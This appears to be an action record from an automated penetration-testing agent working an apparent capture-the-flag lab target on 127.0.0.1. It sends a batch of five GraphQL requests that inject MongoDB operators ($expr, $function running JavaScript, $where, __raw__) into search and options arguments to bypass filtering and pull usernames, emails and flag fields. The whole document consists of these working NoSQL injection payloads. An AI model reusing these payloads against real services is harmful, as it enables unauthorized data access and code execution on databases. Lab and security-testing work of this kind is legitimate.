# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"expr_channel_esc","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\":{\\\\\\\"$expr\\\\\\\":{\\\\\\\"$eq\\\\\\\":[1,1]}}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:5003/api/users"},"reason":"$expr 通道是否可用（与 search={} 基线比较条数）","tool_name":"do_http_request"},{"identifier":"function_channel_esc","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"__raw__\\\\\\\":{\\\\\\\"$function\\\\\\\":{\\\\\\\"body\\\\\\\":\\\\\\\"function(){return true}\\\\\\\",\\\\\\\"args\\\\\\\":[],\\\\\\\"lang\\\\\\\":\\\\\\\"js\\\\\\\"}}}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:5003/api/users"},"reason":"$function JS 通道是否可执行","tool_name":"do_http_request"},{"identifier":"options_where_inject","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"__raw__\\\\\\\":{\\\\\\\"$where\\\\\\\":\\\\\\\"throw 1\\\\\\\"}}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:5003/api/users"},"reason":"options 注入 __raw__.$where 是否进入查询构造","tool_name":"do_http_request"},{"identifier":"options_limit_1000","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"skip\\\\\\\":0,\\\\\\\"limit\\\\\\\":1000}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:5003/api/users"},"reason":"options limit=1000 是否返回超过 2 条记录","tool_name":"do_http_request"},{"identifier":"options_sort_flag","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{\\\\\\\"sort\\\\\\\":{\\\\\\\"flag\\\\\\\":-1}}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:5003/api/users"},"reason":"options sort 是否被接受并影响顺序/报错","tool_name":"do_http_request"}],"identifier":"expr_function_options_batch"}
```

